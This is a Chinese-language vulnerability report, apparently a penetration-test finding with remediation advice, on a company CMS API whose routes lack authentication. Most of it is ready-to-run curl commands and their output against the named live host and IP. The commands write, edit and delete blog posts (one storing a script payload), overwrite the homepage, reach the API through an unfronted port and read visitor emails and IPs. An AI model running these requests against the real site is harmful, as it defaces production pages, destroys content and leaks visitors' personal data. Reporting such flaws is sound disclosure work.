# Lirisoft CMS API —— 全量匿名 CRUD 未授权

## 结论

`api.lirisoft.com` 是 Lirisoft 官网 CMS 的后端，Express 直出 JSON，nginx/1.28.0 前置。
根路径 `/` 自述 21 条路由，其中除下面两条外**没有任何一条声明或执行鉴权**：

    POST /api/admin/login
    POST /api/admin/register

实际调用按路由表逐条打：全部匿名 200。即「有登录口，但所有后台动作都不校验登录态」。
`/api/admin/register` 是桩（恒 201 "Registration endpoint is available but uses a local stub."，不落库，注册后立刻登录仍 401），所以不用指望注册一个号。

业务面无谓词做第二道防线：`/package.json`、`/.env`、`/server.js`、`/.git/config` 全 404（21B JSON），仅 `/api/health` 匿名 200 泄露服务端时间戳。

`api.lirisoft.com`、`www.lirisoft.com`、`test.lirisoft.net` 同源站 52.71.252.71。

## 旁路入口：3005/tcp 裸 Express（无 nginx 前置）

全端口扫描命中 `3005/tcp`，GET `/` 直接 200 并回 `X-Powered-By: Express`、无 `Server: nginx`。
直连 `http://52.71.252.71:3005/api/...` 与经 nginx 443（`--resolve api.lirisoft.com:443:52.71.252.71` + `Host: api.lirisoft.com`）效果完全一致。
⇒ 任何按 Host / location 加在 nginx 上的前置校验（WAF、IP 白名单、路径限流）都可被旁路端口绕过；同时也说明 express 进程自身零鉴权，不是 nginx 没配转发。

## 自述路由（GET / ，200 / 3078B）

    POST   /api/admin/login
    POST   /api/admin/register
    GET    /api/homepage
    POST   /api/homepage
    POST   /api/contact
    GET    /api/contact-submissions
    GET    /api/blogs
    GET    /api/blogs/:id
    POST   /api/blogs
    PUT    /api/blogs/:id
    DELETE /api/blogs/:id
    GET    /api/consultations
    POST   /api/consultations
    GET    /api/quick-enquiries
    POST   /api/quick-enquiries
    ...（共 21 条，提案/询价同类）

## 最小复现（一条命令证伪鉴权）

```bash
T=https://api.lirisoft.com
# 1) 对照：登录口校验口令
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"email":"admin@lirisoft.com","password":"x"}' $T/api/admin/login
# → 401 {"error":"Invalid credentials."}

# 2) 同一条命令，无 token 写生产内容（也可换 http://52.71.252.71:3005）
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"title":"ARTEX-1793624794","slug":"ARTEX-1793624794","content":"x"}' $T/api/blogs
# → 200 {"message":"Blog created successfully","blog":{...,"id":"artex-1793624794","date":"November 2, 2026"}}
```

服务端自己补 `id`（slug 小写化）和 `date`，说明是真落库而非把入参回显。

## 完整 CRUD 闭环（实测记录）

```bash
# 回读：公共列表可见
curl -sk --noproxy '*' $T/api/blogs            # 200 24306B，正文命中该 title
# 改（content 原样存储，可塞 <script>）
curl -sk --noproxy '*' -X PUT -H 'Content-Type: application/json' \
  -d '{"title":"ARTEX-EDITED","content":"<script>document.title=1</script>"}' $T/api/blogs/artex-1793624794
# → 200 {"message":"Blog updated successfully", ...}；GET 回读内容已变
# 删
curl -sk --noproxy '*' -X 'DELETE' $T/api/blogs/artex-1793624794
# → 200 "Blog deleted successfully"；再 GET 同 id → 404 "Blog not found"
```

关键细节：URL 里必须用响应返回的 `blog.id`（小写），用原始 slug 做 PUT 会 404 "Blog not found"。

## 破坏性影响：首页配置整篇覆盖

`POST /api/homepage` 的 body 被**整篇**写成首页 JSON，不是合并：

```bash
curl -sk --noproxy '*' $T/api/homepage -o homepage.bak.json      # 覆盖前 29585B
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{"heroTitle":"ARTEX793"}' $T/api/homepage
# → 200 "JSON data updated successfully"
curl -sk --noproxy '*' $T/api/homepage
# → 200 {"heroTitle":"ARTEX793",...}；未覆盖字段全部被抹掉，传 {} 则整页变 2B "{}"
```

线上首页立即变样。利用前一定先备份，利用后原样回灌。

## 表单 / 询盘写入 + 访客数据匿名读取

```bash
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"name":"ARTEX-<ts>","email":"a@example.com","message":"probe"}' $T/api/contact
# → 200 "Contact information saved successfully"

curl -sk --noproxy '*' -X POST -H 'Content-Type: application/json' \
  -d '{"name":"ARTEX793Q","email":"q@example.com"}' $T/api/quick-enquiries
# → 201 Created {"success":true,"data":{"id":5,"name":"ARTEX793Q",...}}
```

读取面同样全匿名：`GET /api/contact`、`/api/contact-submissions`、`/api/quick-enquiries`、`/api/homepage`
→ 200，含访客 name/email/message/**ip_address**/**user_agent**/created_at。
`/api/quick-enquiries` 无验证码无限流，可批量污染/刷库。

## 判据汇总

| 观察 | 判定 |
| --- | --- |
| login 错口令 401 | 存在登录机制（对照基线） |
| POST /api/blogs 无 token 200 且返回服务端生成的 id/date | 未授权写入成立 |
| PUT/DELETE 对任意已有 id 生效 | 编辑 + 删除权限成立 |
| POST /api/homepage 200 且回读被替换/长度塌缩 | 影响面直达生产页面 |
| GET /api/contact、/api/quick-enquiries 匿名返回访客 IP/UA | 访客个人数据泄露 |
| 3005 裸口 200 + X-Powered-By: Express，与 443 行为一致 | 存在旁路入口，前置校验可绕 |
| 响应头 X-Powered-By: Express | 同套系统指纹，可移植 |

## 修复建议（写给开发）

给 `/api/*` 加统一鉴权中间件，登录态走 Bearer/JWT，把 `/api/admin/*` 之外的写方法（POST/PUT/DELETE）全部纳入；`/api/homepage` 从整篇覆盖改为部分合并；`/api/admin/register` 落库并做邮箱唯一性；Express 进程监听 3005 时别只依赖 nginx 侧策略。